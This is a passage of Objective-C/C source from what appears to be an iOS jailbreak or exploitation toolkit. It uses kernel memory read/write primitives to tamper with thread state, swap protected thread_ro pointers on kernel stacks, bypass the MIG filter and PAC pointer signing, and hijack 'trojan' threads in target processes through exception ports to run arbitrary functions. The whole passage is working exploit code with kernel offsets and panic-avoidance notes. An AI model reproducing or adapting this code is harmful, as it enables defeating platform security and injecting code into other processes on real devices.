    if (!ds_kwrite64_exact(thread + off_thread_mach_exc_info_os_reason, osType)) return 0;
    if (!ds_kwrite64_exact(thread + off_thread_mach_exc_info_code, guardCode)) return 0;
    if (!ds_kwrite64_exact(thread + off_thread_mach_exc_info_code + 8, 0)) return 0;
    uint64_t astq = 0;
    if (!ds_kread64_checked(thread + off_thread_ast - 4, &astq)) return 0;
    uint64_t astnq = astq | (RC_TERM_AST_MACH_EXCEPTION << 32);
    if (!ds_kwrite64_exact(thread + off_thread_ast - 4, astnq)) return 0;
    uint64_t astq2 = 0;
    if (!ds_kread64_checked(thread + off_thread_ast - 4, &astq2)) return 0;
    uint32_t ast = (uint32_t)(astq2 >> 32);
    if (!(ast & RC_TERM_AST_MACH_EXCEPTION)) {
        printf("(rc.term) guard: AST set failed ast=0x%x\n", ast);
        return 0;
    }
    uint64_t cpu = 0;
    if (ds_kread64_checked(thread + rc_thread_cpu_offset(), &cpu) && rc_is_kernel_ptr(cpu)) {
        uint64_t active = 0;
        if (ds_kread64_checked(cpu + 0x30ULL, &active) && rc_same_ptr(active, thread)) {
            uint64_t pq = 0;
            if (ds_kread64_checked(cpu + 0x4cULL - 4, &pq)) {
                uint64_t pnq = pq | (RC_TERM_AST_MACH_EXCEPTION << 32);
                (void)ds_kwrite64_exact(cpu + 0x4cULL - 4, pnq);
            }
        }
    }
    printf("(rc.term) guard: thread=0x%llx task=0x%llx guard=0x%x ast=0x%x code=0x%llx\n",
           (unsigned long long)thread, (unsigned long long)task, newGuard, ast,
           (unsigned long long)guardCode);
    return 1;
}

static volatile int gRcInflight = 0;
static uint64_t rc_term_session_call(rc_term_session_t *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs) {
    if (!s || !s->active) return 0;
    if (timeoutMs < 1000) timeoutMs = 1000;
    if (!s->havePending) {
        if (!waitexc(s->exPort, &s->pending, timeoutMs, false)) return 0;
        s->havePending = 1;
    }
    excmsg exc = s->pending;
    s->havePending = 0;
    arm_thread_state64_internal st = exc.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args ? args[i] : 0;
    for (int i = nargs; i < 8; i++) st.__x[i] = 0;
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    st.__pc = nativestrip(fn);
    st.__lr = nativestrip(RC_TERM_FAKE_LR);
    st.__flags = 0;
    if (!rc_term_clear_in_mach_exception(s->thread)) {
        printf("(rc.term) call: cannot clear TH_IN_MACH_EXCEPTION; aborting\n");
        return 0;
    }
    if (!statereply(&exc, &st)) return 0;
    excmsg exc2;
    memset(&exc2, 0, sizeof(exc2));
    if (!waitexc(s->exPort, &exc2, timeoutMs, false)) {
        uint64_t tro = thread_get_t_tro(s->thread);
        uint64_t acts = tro ? ds_kread64(tro + 0x30ULL) : 0;
        uint64_t gpRaw = acts ? ds_kread64(acts + 12ULL * 0x20ULL) : 0;
        uint64_t baRaw = acts ? ds_kread64(acts + 1ULL * 0x20ULL) : 0;
        uint64_t flagsQ = 0, opts = 0; uint32_t ast = 0;
        ds_kread64_checked(s->thread + RC_TERM_THREAD_MACHINE_FLAGS, &flagsQ);
        ds_kread64_checked(s->thread + RC_TERM_THREAD_OPTIONS, &opts);
        ast = ds_kread32(s->thread + off_thread_ast);
        printf("(rc.term) call: no return exception fn=0x%llx strip=0x%llx thread=0x%llx alive=%d flagsQ=0x%llx opts=0x%llx ast=0x%x tro=0x%llx acts=0x%llx gport=0x%llx baport=0x%llx\n",
               (unsigned long long)fn, (unsigned long long)nativestrip(fn),
               (unsigned long long)s->thread, rc_term_task_has_thread(s->task, s->thread),
               (unsigned long long)flagsQ, (unsigned long long)opts, ast,
               (unsigned long long)tro, (unsigned long long)acts,
               (unsigned long long)rc_unpac39_ptr(gpRaw),
               (unsigned long long)rc_unpac39_ptr(baRaw));
        fflush(stdout);
        return 0;
    }
    s->pending = exc2;
    s->havePending = 1;
    uint64_t ret = exc2.threadState.__x[0];
    uint64_t pc = nativestrip(exc2.threadState.__pc);
    if (pc != RC_TERM_FAKE_LR) {
        printf("(rc.term) call: unexpected return fault pc=0x%llx lr=0x%llx type=%u fn=0x%llx ret=0x%llx\n",
               (unsigned long long)pc, (unsigned long long)exc2.threadState.__lr,
               exc2.exception, (unsigned long long)fn, (unsigned long long)ret);
    }
    return ret;
}

// Call thread_resume(synthPort) on the original thread and collect BOTH
// expected exception messages: the original thread's return fault at
// RC_TERM_FAKE_LR and the synthetic thread's EXC_GUARD park trap.  Their
// arrival order is racy (the synthetic thread can trap before the original
// thread returns), so classify by exception type/PC instead of assuming the
// first message is the original return fault.
static int rc_term_resume_synthetic(rc_term_session_t *s, uint64_t resumeFn,
                                    uint64_t synthPort, excmsg *outSynth,
                                    excmsg *outOrig, int timeoutMs) {
    if (!s || !s->active || !s->havePending || !outSynth || !outOrig) return 0;
    excmsg exc = s->pending;
    s->havePending = 0;
    arm_thread_state64_internal st = exc.threadState;
    st.__x[0] = synthPort;
    for (int i = 1; i < 8; i++) st.__x[i] = 0;
    st.__pc = nativestrip(resumeFn);
    st.__lr = nativestrip(RC_TERM_FAKE_LR);
    st.__flags = 0;
    if (!rc_term_clear_in_mach_exception(s->thread)) {
        printf("(rc.term) resume_synth: cannot clear TH_IN_MACH_EXCEPTION\n");
        return 0;
    }
    if (!statereply(&exc, &st)) return 0;
    int gotOrig = 0, gotSynth = 0;
    int waited = 0;
    while (waited < timeoutMs && !(gotOrig && gotSynth)) {
        excmsg m;
        memset(&m, 0, sizeof(m));
        int slice = timeoutMs - waited;
        if (slice > 1000) slice = 1000;
        if (!waitexc(s->exPort, &m, slice, false)) {
            waited += slice;
            continue;
        }
        if (m.exception == 12 && !gotSynth) {
            *outSynth = m;
            gotSynth = 1;
            printf("(rc.term) resume_synth: got synthetic guard pc=0x%llx\n",
                   (unsigned long long)nativestrip(m.threadState.__pc));
            fflush(stdout);
        } else if (!gotOrig && nativestrip(m.threadState.__pc) == RC_TERM_FAKE_LR) {
            *outOrig = m;
            gotOrig = 1;
            printf("(rc.term) resume_synth: got original return fault pc=0x%llx\n",
                   (unsigned long long)nativestrip(m.threadState.__pc));
            fflush(stdout);
        } else {
            printf("(rc.term) resume_synth: unexpected message type=%u pc=0x%llx lr=0x%llx; replying own state\n",
                   m.exception, (unsigned long long)nativestrip(m.threadState.__pc),
                   (unsigned long long)nativestrip(m.threadState.__lr));
            fflush(stdout);
            statereply(&m, &m.threadState);
        }
    }
    if (gotOrig) {
        s->pending = *outOrig;
        s->havePending = 1;
    }
    if (gotOrig && !gotSynth) {
        printf("(rc.term) resume_synth: original thread resumeFn returned 0x%llx (synthPort=0x%llx); synthetic guard never arrived\n",
               (unsigned long long)outOrig->threadState.__x[0], (unsigned long long)synthPort);
        fflush(stdout);
    }
    printf("(rc.term) resume_synth: gotOrig=%d gotSynth=%d\n", gotOrig, gotSynth);
    fflush(stdout);
    return gotOrig && gotSynth;
}

static int rc_term_session_stop(rc_term_session_t *s, int timeoutMs) {
    if (!s || !s->active) return 0;
    if (!s->havePending) {
        if (!waitexc(s->exPort, &s->pending, timeoutMs > 0 ? timeoutMs : 2000, false)) {
            printf("(rc.term) stop: no pending exception to restore\n");
            return 0;
        }
        s->havePending = 1;
    }
    if (!rc_term_clear_in_mach_exception(s->thread)) {
        printf("(rc.term) stop: cannot clear TH_IN_MACH_EXCEPTION\n");
        return 0;
    }
    if (!statereply(&s->pending, &s->original)) return 0;
    s->havePending = 0;
    printf("(rc.term) stop: restored pc=0x%llx lr=0x%llx sp=0x%llx flags=0x%x\n",
           (unsigned long long)s->original.__pc, (unsigned long long)s->original.__lr,
           (unsigned long long)s->original.__sp, s->original.__flags);
    return 1;
}

static int rc_term_session_resume(rc_term_session_t *s, uint64_t guardCode) {
    if (!s || !s->active || s->havePending) return 0;
    if (!rc_term_inject_guard(s, s->thread, s->task, guardCode)) return 0;
    excmsg exc;
    memset(&exc, 0, sizeof(exc));
    if (!waitexc(s->exPort, &exc, 10000, false)) return 0;
    if (exc.exception != 12) {
        printf("(rc.term) resume: unexpected exception %u\n", exc.exception);
        statereply(&exc, &exc.threadState);
        return 0;
    }
    s->original = exc.threadState;
    s->haveOriginal = 1;
    s->pending = exc;
    s->havePending = 1;
    printf("(rc.term) resume: ready pc=0x%llx sp=0x%llx\n",
           (unsigned long long)s->original.__pc, (unsigned long long)s->original.__sp);
    return 1;
}


static uint64_t rc_unpac39_ptr(uint64_t v) {
    if (!v) return 0;
    return lara_profile_preserve_ptr(v);
}

// Terminus-style blocked helper x27 locator for 24A435:
// thread_set_exception_ports_internal (0xabe5448) calls lck_mtx_lock at
// 0xabe5560 and continues at 0xabe5564. lck_mtx_lock spills x27 at fp-0x48.
static uint64_t rc_term_find_spilled_tro(uint64_t kstack, uint64_t dummyTro) {
    uint64_t fp = 0, sp = 0;
    if (!ds_kread64_checked(kstack + 0x50ULL, &fp) ||
        !ds_kread64_checked(kstack + 0x60ULL, &sp)) return 0;
    for (int i = 0; i < 24; i++) {
        if (!rc_is_kernel_ptr(fp) || fp <= sp || fp >= kstack) break;
        uint64_t lrRaw = 0, prevRaw = 0;
        if (!ds_kread64_checked(fp + 8ULL, &lrRaw) || !ds_kread64_checked(fp, &prevRaw)) break;
        uint64_t prev = rc_unpac39_ptr(prevRaw);
        uint64_t lo = sp;
        uint64_t hi = fp;
        if (hi > lo && hi - lo > 0x400) lo = hi - 0x400;
        for (uint64_t slot = (lo & ~7ULL); slot + 8 <= hi; slot += 8) {
            uint64_t v = 0;
            if (!ds_kread64_checked(slot, &v)) continue;
            if (v == dummyTro) {
                printf("(rc.term) spilled frame %d fp=0x%llx slot=0x%llx\n",
                       i, (unsigned long long)fp, (unsigned long long)slot);
                fflush(stdout);
                return slot;
            }
        }
        fp = prev;
    }
    return 0;
}

@implementation RemoteCall

+ (NSString *)lastInitError {
    return g_rc_last_init_error;
}

+ (BOOL)isLiveContainerRuntime {
    return islcruntime();
}

+ (BOOL)isLiveProcessRuntime {
    return rc_livecontainer_is_actual_liveprocess(islcruntime());
}

- (void)saveInjectedTargetStateForThread:(uint64_t)thread {
    _injectedTro = thread_get_t_tro(thread);
    _injectedTroActionsBefore = 0;
    _injectedActionsSaved = false;
}

- (void)restoreInjectedThreadState {
    if (self.threadList.count) {
        for (NSNumber *n in self.threadList) {
            uint64_t t = n.unsignedLongLongValue;
            if (rc_is_kernel_ptr(t) && rc_same_ptr(thread_get_task(t), _taskAddr)) clearguardexc(t);
        }
    }
    if (rc_is_kernel_ptr(_trojanThreadAddr) && rc_same_ptr(thread_get_task(_trojanThreadAddr), _taskAddr)) {
        clearguardexc(_trojanThreadAddr);
    }
    // thread_ro lives in the RO zone (SPTM-protected). Never kwrite tro+0x30 or
    // action slots from here: panic 42 faulted at FAR=targetTro+0x30. Any action
    // installed via the kernel path is left alone; AST/mach_exc_info are cleared
    // above and task_exc_guard is restored below.
    if (_injectedTro) {
        printf("(rc) skip thread_ro action restore tro=0x%llx (RO zone)\n",
               (unsigned long long)_injectedTro);
        fflush(stdout);
    }
    _injectedTro = 0;
    _injectedTroActionsBefore = 0;
    _injectedActionsSaved = false;
    _trojanThreadAddr = 0;
}

- (void)restoreInjectedTargetState {
    if (_taskAddr && _pid > 0 && !rc_term_task_still_alive(_taskAddr, _pid)) {
        printf("(rc.term) target pid=%d task=0x%llx is gone; skipping target state restore\n",
               _pid, (unsigned long long)_taskAddr);
        fflush(stdout);
        if (_targetExcGuardSaved) {
            rc_excguard_release(_taskAddr, 0);
            _targetExcGuardSaved = false;
        }
        _trojanThreadAddr = 0;
        _injectedTro = 0;
        return;
    }
    [self restoreInjectedThreadState];
    if (_targetExcGuardSaved) {
        rc_excguard_release(_taskAddr, 1);
        _targetExcGuardSaved = false;
    }
}

// bool set_exception_port_on_thread(mach_port_t exceptionPort, uint64_t currThread, bool useMigFilterBypass) {
- (BOOL)setExceptionPortOnThread:(mach_port_t)exceptionPort forThread:(uint64_t)currThread useMigFilterBypass:(BOOL)useMigFilterBypass {
    if (rc_is_ios16()) {
        return [self setExceptionPortOnThreadIOS16:exceptionPort forThread:currThread useMigFilterBypass:useMigFilterBypass];
    }

    bool success = false;
    void* thread_set_exception_ports_addr = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    void* pthread_exit_addr = dlsym(RTLD_DEFAULT, "pthread_exit");
    if (!thread_set_exception_ports_addr || !pthread_exit_addr) {
        return false;
    }
    
    pthread_t pthread = NULL;
    int pthreadErr = pthread_create_suspended_np(&pthread, NULL,
        (void *(*)(void *))thread_set_exception_ports_addr, NULL);
    if (pthreadErr != 0 || !pthread) {
        return false;
    }
    
    mach_port_t machThread = pthread_mach_thread_np(pthread);
    if (machThread == MACH_PORT_NULL) {
        pthread_cancel(pthread);
        return false;
    }

    uint64_t machThreadAddr = rc_task_get_ipc_port_kobject(task_self(), machThread);
    if (!machThreadAddr) {
        pthread_cancel(pthread);
        return false;
    }

    if(useMigFilterBypass) {
        mig_bypass_monitor_threads(_selfThreadAddr, machThreadAddr);
    }

    arm_thread_state64_internal state;
    memset(&state, 0, sizeof(state));
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(machThread, ARM_THREAD_STATE64, (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        pthread_cancel(pthread);
        return false;
    }
    
    uint64_t diver = 0;
    diver = (uint64_t)state.__flags & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;
    
    arm_thread_state64_set_pc_fptr(state, thread_set_exception_ports_addr);
    arm_thread_state64_set_lr_fptr(state, pthread_exit_addr);
    
    uint64_t exceptionMask = EXC_MASK_GUARD |
                             EXC_MASK_BAD_ACCESS |
                             EXC_MASK_BAD_INSTRUCTION |
                             EXC_MASK_BREAKPOINT |
                             EXC_MASK_ARITHMETIC;

    state.__x[0] = _dummyThreadMach;
    state.__x[1] = exceptionMask;
    state.__x[2] = exceptionPort;
    state.__x[3] = EXCEPTION_STATE | MACH_EXCEPTION_CODES;
    state.__x[4] = ARM_THREAD_STATE64;
    
    if(useMigFilterBypass)
        usleep(100000);
    
    if (!threadsetstate(machThread, machThreadAddr,
                                  (arm_thread_state64_internal *)&state)) {
        pthread_cancel(pthread);
        return false;
    }
    
    if(useMigFilterBypass)
        usleep(100000);
    
    uint64_t dummyMutexOrig = 0;
    bool dummyMutexArmed = false;
    uint64_t dummyMutexAddr = _dummyThreadAddr + off_thread_mutex_lck_mtx_data;
    if (!ds_kread64_checked(dummyMutexAddr, &dummyMutexOrig)) {
        printf("(rc) failed to read dummy thread mutex; aborting TRO swap\n");
        fflush(stdout);
        pthread_cancel(pthread);
        return false;
    }
    if (!ds_kwrite64_exact(dummyMutexAddr, (uint64_t)_selfThreadCtid)) {
        uint64_t now = 0;
        ds_kread64_checked(dummyMutexAddr, &now);
        printf("(rc) failed to arm dummy thread mutex (now=0x%llx expect=0x%x); aborting TRO swap\n",
               (unsigned long long)now, _selfThreadCtid);
        fflush(stdout);
        ds_kwrite64_exact(dummyMutexAddr, dummyMutexOrig);
        pthread_cancel(pthread);
        return false;
    }
    dummyMutexArmed = true;
    if (!threadresume(machThread)) {
        ds_kwrite64_exact(dummyMutexAddr, dummyMutexOrig);
        pthread_cancel(pthread);
        return false;
    }

    uint64_t expectedPortAddr = exceptionPort ? rc_task_get_ipc_port_object(task_self(), exceptionPort) : 0;
    uint64_t targetTro = thread_get_t_tro(currThread);
    uint64_t needleVal = _dummyThreadTro;
    bool swapDone = false;
    for (int i = 0; i < 10 && !swapDone; i++)
    {
        usleep(i == 0 ? 20000 : 50000);

        uint64_t kstack = 0;
        if (!thread_get_kstackptr_checked(machThreadAddr, &kstack) || !kstack) {
            printf("(rc) [iter %d] Failed to get kstack. Retry...\n", i);
            fflush(stdout);
            continue;
        }

        uint64_t kernelSP = 0;
        if (!ds_kread64_checked(kstack + off_arm_kernel_saved_state_sp, &kernelSP) || !kernelSP) {
            printf("(rc) [iter %d] Failed to get SP. Retry...\n", i);
            fflush(stdout);
            continue;
        }
        usleep(100);

        printf("(rc) [iter %d] kstack=0x%llx kernelSP=0x%llx\n", i,
               (unsigned long long)kstack, (unsigned long long)kernelSP);
        fflush(stdout);

        bool foundAny = false;
        // Terminus-style exact slot: saved x27 in arm_kernel_saved_state at
        // kstack+0x40, or the lck_mtx_lock frame spill at fp-0x48.
        uint64_t spilledSlot = rc_term_find_spilled_tro(kstack, needleVal);
        uint64_t savedX27 = 0;
        ds_kread64_checked(kstack + 0x40ULL, &savedX27);
        uint64_t spilledVal = 0;
        if (spilledSlot) ds_kread64_checked(spilledSlot, &spilledVal);
        printf("(rc.term) [iter %d] savedX27=0x%llx spilledSlot=0x%llx spilledVal=0x%llx dummyTro=0x%llx\n",
               i, (unsigned long long)savedX27, (unsigned long long)spilledSlot,
               (unsigned long long)spilledVal, (unsigned long long)needleVal);
        fflush(stdout);
        uint64_t slot = 0;
        if (spilledSlot && spilledVal == needleVal) slot = spilledSlot;
        else if (savedX27 == needleVal) slot = kstack + 0x40ULL;
        if (slot) {
            printf("(rc.term) [iter %d] patch slot=0x%llx dummyTro=0x%llx targetTro=0x%llx\n",
                   i, (unsigned long long)slot, (unsigned long long)needleVal,
                   (unsigned long long)targetTro);
            fflush(stdout);
            if (ds_kwrite64_exact(slot, targetTro)) {
                uint64_t back = 0;
                ds_kread64_checked(slot, &back);
                swapDone = (back == targetTro);
                printf("(rc) [iter %d] TRO swap %s slot=0x%llx back=0x%llx\n",
                       i, swapDone ? "SUCCESS!" : "verify failed", (unsigned long long)slot,
                       (unsigned long long)back);
                fflush(stdout);
            }
        }
        if (!swapDone) {
            swapDone = rc_scan_tro_range(kernelSP + 0x100ULL, 0x100ULL, needleVal, exceptionMask,
                                         _taskAddr, currThread, i, &foundAny);
            if (!swapDone && !foundAny) {
                uint64_t pageBase = kernelSP & ~0xfffULL;
                swapDone = rc_scan_tro_range(pageBase, 0x1000ULL, needleVal, exceptionMask,
                                             _taskAddr, currThread, i, &foundAny);
                if (!swapDone && !foundAny) {
                    swapDone = rc_scan_tro_range(pageBase + 0x1000ULL, 0x1000ULL, needleVal, exceptionMask,
                                                 _taskAddr, currThread, i, &foundAny);
                }
            }
        }
        if (!swapDone && !foundAny) {
            printf("(rc) [iter %d] Couldn't find g_RC_dummyThreadTro=0x%llx near SP=0x%llx\n",
                   i, (unsigned long long)needleVal, (unsigned long long)kernelSP);
            fflush(stdout);
        }
    }

    // Upstream release sequence: arm the lock word with the waiter bit, then call
    // thread_set_exception_ports(dummy, mask=0) from the main thread. lck_mtx_lock
    // in that call sees the turnstile waiter and sets 0x40000000 on the lock word;
    // the unlock fastpath then fails and runs lck_mtx_unlock, which wakes the helper.
    // Restoring lock word to plain 0 is NOT enough (helper sleeps on turnstile).
    if (dummyMutexArmed) {
        uint64_t waiterGrp = 0, dummy430 = 0;
        ds_kread64_checked(dummyMutexAddr + 4ULL, &waiterGrp);
        ds_kread64_checked(_dummyThreadAddr + 0x430ULL, &dummy430);
        printf("(rc) releasing helper: lock=0x%llx waiter_grp=0x%llx dummy430=0x%llx target430=0x%llx\n",
               (unsigned long long)ds_kread64(dummyMutexAddr),
               (unsigned long long)waiterGrp,
               (unsigned long long)dummy430,
               (unsigned long long)ds_kread64(currThread + 0x430ULL));
        fflush(stdout);
        if (!ds_kwrite64_exact(dummyMutexAddr, 0x40000000ULL)) {
            ds_kwrite32_exact(dummyMutexAddr, 0x40000000U);
        }
        thread_set_exception_ports(_dummyThreadMach, 0,
                                   swapDone ? exceptionPort : MACH_PORT_NULL,
                                   EXCEPTION_STATE | MACH_EXCEPTION_CODES,
                                   ARM_THREAD_STATE64);
        uint64_t afterLock = 0;
        ds_kread64_checked(dummyMutexAddr, &afterLock);
        uint64_t tActions = 0;
        ds_kread64_checked(targetTro + 0x30ULL, &tActions);
        printf("(rc) helper release call returned lock=0x%llx targetTro=0x%llx actions=0x%llx\n",
               (unsigned long long)afterLock, (unsigned long long)targetTro,
               (unsigned long long)tActions);
        fflush(stdout);
    }

    bool actionOk = false;
    if (swapDone) {
        if (expectedPortAddr && targetTro) {
            for (int p = 0; p < 100; p++) {
                usleep(5000);
                uint64_t actions = 0;
                if (!ds_kread64_checked(targetTro + 0x30ULL, &actions) || !rc_is_kernel_ptr(actions)) continue;
                uint64_t portRaw = 0;
                if (!ds_kread64_checked(actions + 12ULL * 0x20ULL, &portRaw)) continue;
                uint64_t port = rc_unpac39_ptr(portRaw);
                if (p == 0) {
                    printf("(rc) action[12] raw=0x%llx dec=0x%llx expect=0x%llx\n",
                           (unsigned long long)portRaw, (unsigned long long)port,
                           (unsigned long long)expectedPortAddr);
                    fflush(stdout);
                }
                if (port == expectedPortAddr) {
                    actionOk = true;
                    break;
                }
            }
            printf("(rc) target action after helper release ok=%d expected_port=0x%llx\n",
                   actionOk ? 1 : 0, (unsigned long long)expectedPortAddr);
            fflush(stdout);
        } else {
            actionOk = true;
        }
    }
    success = swapDone && actionOk;

    // Wait briefly for the helper to exit, but never block indefinitely.
    for (int h = 0; h < 40; h++) {
        uint64_t hk = 0;
        if (thread_get_kstackptr_checked(machThreadAddr, &hk) && !hk) break;
        usleep(5000);
    }

    printf("(rc) set_exception_port_on_thread returning success=%d\n", success);
    fflush(stdout);
    if (useMigFilterBypass)
        usleep(100000);

    return success;
}

// void sign_state(uint64_t signingThread, arm_thread_state64_internal *state, uint64_t pc, uint64_t lr)
- (void)signState:(uint64_t)signingThread withState:(arm_thread_state64_internal *)state pc:(uint64_t)pc lr:(uint64_t)lr
{
    if(is_pac_supported()) {
        uint64_t diver = 0;
        diver = (uint64_t)state->__flags & __DARWIN_ARM_THREAD_STATE64_USER_DIVERSIFIER_MASK;
        uint64_t discPC = ptrauthblend(diver, ptrauthstrdisc("pc"));
        uint64_t discLR = ptrauthblend(diver, ptrauthstrdisc("lr"));
        uint64_t strippedPC = nativestrip(pc);
        uint64_t strippedLR = nativestrip(lr);
        uint64_t signedPC = 0;
        uint64_t signedLR = 0;
        
        if (pc) {
            signedPC = remotepac(signingThread, pc, discPC);
            if (!signedPC || signedPC == UINT64_MAX) {
                signedPC = strippedPC;
            }
        }
        if (lr) {
            signedLR = remotepac(signingThread, lr, discLR);
            if (!signedLR || signedLR == UINT64_MAX) {
                signedLR = strippedLR;
            }
        }

        printf("(rc) signState: thread=0x%llx flags_before=0x%x diver=0x%llx pc_raw=0x%llx pc_signed=0x%llx lr_raw=0x%llx lr_signed=0x%llx\n",
               signingThread,
               state->__flags,
               diver,
               strippedPC,
               signedPC,
               strippedLR,
               signedLR);
        fflush(stdout);
        rc_ios16_log_return_path_thread(signingThread, "signState");

        uint32_t flags = state->__flags;
        flags &= ~(__DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_PC |
                   __DARWIN_ARM_THREAD_STATE64_FLAGS_KERNEL_SIGNED_LR |
                   __DARWIN_ARM_THREAD_STATE64_FLAGS_IB_SIGNED_LR);
        state->__flags = flags;
        if (pc) state->__pc = signedPC;
        if (lr) state->__lr = signedLR;
        if (rc_is_ios16()) {
            RC_IOS16_DEBUG_LOG("(rc.iOS16) signState flags after clear: flags_after=0x%x pc_set=%d lr_set=%d\n",
                   state->__flags,
                   pc != 0,
                   lr != 0);
            fflush(stdout);
        }
        return;
    }
    
    if(!is_pac_supported()) {
        if (pc) state->__pc = pc;
        if (lr) state->__lr = lr;
    }
}

//uint64_t do_remote_call_temp(int timeout, const char *name,
//                             uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
//                             uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
- (NSUInteger)doRemoteCallTempWithTimeout:(int)timeout functionName:(char *)name functionPointer:(void*)ptr
                                     args:(uint64_t *)args argCount:(NSUInteger)argCount
{
    if (_termSession) {
        int t = (timeout > 10000) ? timeout : 10000;
        return (NSUInteger)rc_term_session_call((rc_term_session_t *)_termSession,
            (uint64_t)(uintptr_t)ptr, args, (int)argCount, NULL, 0, t);
    }
    return [self doRemoteCallInternalTimeout:timeout exceptionPort:_firstExceptionPort
                                                 lrMarker:(_firstThreadReturnTrap ?: FAKE_LR_TROJAN_CREATOR) functionName:name functionPointer:ptr args:args argCount:argCount];
}

- (NSUInteger)doRemoteCallWithPendingException:(excmsg *)exc
                                       timeout:(int)timeout
                                 exceptionPort:(mach_port_t)exceptionPort
                                      lrMarker:(uint64_t)lrMarker
                                  functionName:(char *)name
                               functionPointer:(void *)ptr
                                          args:(uint64_t *)args
                                      argCount:(NSUInteger)argCount
{
    int newTimeout = (10000 > timeout) ? 10000 : timeout;
    uint64_t pcAddr = nativestrip((uint64_t)ptr);

    if (argCount > 8) {
        uint64_t sp = nativestrip(exc->threadState.__sp);
        for (NSUInteger i = 8; i < argCount; i++) {
            self[sp + ((i - 8) * sizeof(uint64_t))].value64 = args[i];
        }
        argCount = 8;
    }
    memcpy(&exc->threadState.__x[0], args, argCount * sizeof(uint64_t));
    bzero(&exc->threadState.__x[argCount], (8 - argCount) * sizeof(uint64_t));
    [self signState:_trojanThreadAddr withState:&exc->threadState pc:pcAddr lr:lrMarker];
    if (_liveContainerRuntime && is_pac_supported() &&
        (exc->threadState.__pc == pcAddr || exc->threadState.__lr == nativestrip(lrMarker))) {
        self.lastError = @"LiveContainer RemoteCall PAC signing returned raw pointers.";
        return 0;
    }

    if (!statereply(exc, &exc->threadState)) {
        return 0;
    }

    if (timeout < 0) {
        return 0;
    }

    excmsg exc2;
    if (!waitexc(exceptionPort, &exc2, newTimeout, false)) {
        return 0;
    }
    uint64_t returnPC = nativestrip(exc2.threadState.__pc);
    uint64_t returnLR = nativestrip(exc2.threadState.__lr);
    if (returnPC != nativestrip(lrMarker) && returnLR != nativestrip(lrMarker)) {
        self.lastError = [NSString stringWithFormat:@"Unexpected trap after %s: pc=0x%llx lr=0x%llx", name, exc2.threadState.__pc, exc2.threadState.__lr];
        return 0;
    }

    uint64_t retValue = exc2.threadState.__x[0];
    if (!statereply(&exc2, &exc2.threadState)) {
        return 0;
    }

    return retValue;
}

//uint64_t do_remote_call_stable(int timeout, const char *name,
//                               uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
//                               uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
- (NSUInteger)doRemoteCallStableWithTimeout:(int)timeout functionName:(char *)name functionPointer:(void*)pcAddr
                            args:(uint64_t *)args argCount:(NSUInteger)argCount
{
    __sync_fetch_and_add(&gRcInflight, 1);
    NSUInteger ret = 0;
    if (_termSession) {
        int t = (timeout > 10000) ? timeout : 10000;
        ret = (NSUInteger)rc_term_session_call((rc_term_session_t *)_termSession,
            (uint64_t)(uintptr_t)pcAddr, args, (int)argCount, NULL, 0, t);
    } else if (!_creatingExtraThread) {
        ret = [self doRemoteCallTempWithTimeout:timeout functionName:name functionPointer:pcAddr args:args argCount:argCount];
    } else {
        ret = [self doRemoteCallInternalTimeout:timeout exceptionPort:_secondExceptionPort lrMarker:(_secondThreadReturnTrap ?: FAKE_LR_TROJAN)
                                functionName:name functionPointer:pcAddr args:args argCount:argCount];
    }
    __sync_fetch_and_sub(&gRcInflight, 1);
    return ret;
}

//uint64_t do_remote_call_temp(int timeout, const char *name,
//                             uint64_t x0, uint64_t x1, uint64_t x2, uint64_t x3,
//                             uint64_t x4, uint64_t x5, uint64_t x6, uint64_t x7)
- (NSUInteger)doRemoteCallInternalTimeout:(int)timeout exceptionPort:(mach_port_t)exceptionPort
                                 lrMarker:(uint64_t)lrMarker
                             functionName:(char *)name functionPointer:(void*)ptr
                                     args:(uint64_t *)args argCount:(NSUInteger)argCount
{
    int newTimeout = (10000 > timeout) ? 10000 : timeout;
    uint64_t pcAddr = nativestrip((uint64_t)ptr);
    printf("(rc) pcAddr for %s: 0x%llx\n", name, pcAddr);
    fflush(stdout);
    BOOL isTempCall = (exceptionPort == _firstExceptionPort);

    excmsg exc;
    printf("(rc) Waiting for exception...\n");
    fflush(stdout);
    const char *threadStr = isTempCall ? "original" : "new";
    if (!waitexc(exceptionPort, &exc, newTimeout, false)) {
        printf("(rc) Don't receive first exception on %s thread\n", threadStr);
        return 0;
    }
    printf("(rc) Exception received, setting up args and replying: name=%s temp=%d exc=0x%x code=[0x%llx 0x%llx] pc=0x%llx lr=0x%llx sp=0x%llx flags=0x%x trojan=0x%llx\n",
           name, isTempCall,
           exc.exception,
           exc.codeFirst,
           exc.codeSecond,
           exc.threadState.__pc,
           exc.threadState.__lr,
           exc.threadState.__sp,
           exc.threadState.__flags,
           _trojanThreadAddr);
    fflush(stdout);
    rc_ios16_log_return_path_thread(_trojanThreadAddr, "remote-call-before-reply");

    if (argCount > 8) {
        uint64_t sp = nativestrip(exc.threadState.__sp);
        for (int i = 8; i < argCount; i++) {
            self[sp + ((i - 8) * sizeof(uint64_t))].value64 = args[i];
        }
        argCount = 8;
    }
    memcpy(&exc.threadState.__x[0], args, argCount * sizeof(uint64_t));
    bzero(&exc.threadState.__x[argCount], (8 - argCount) * sizeof(uint64_t));
    [self signState:_trojanThreadAddr withState:&exc.threadState pc:pcAddr lr:lrMarker];
    printf("(rc) Replying remote call: name=%s pc=0x%llx lr=0x%llx sp=0x%llx flags=0x%x x0=0x%llx x1=0x%llx\n",
           name,
           exc.threadState.__pc,
           exc.threadState.__lr,
           exc.threadState.__sp,
           exc.threadState.__flags,
           exc.threadState.__x[0],
           exc.threadState.__x[1]);
    fflush(stdout);
    if (!statereply(&exc, &exc.threadState)) {
        return 0;
    }

    if (timeout < 0) {
        if (ptr == pthread_exit) {
            printf("(rc) Trojan thread cleanup\n");
        }
        return 0;
    }

    excmsg exc2;
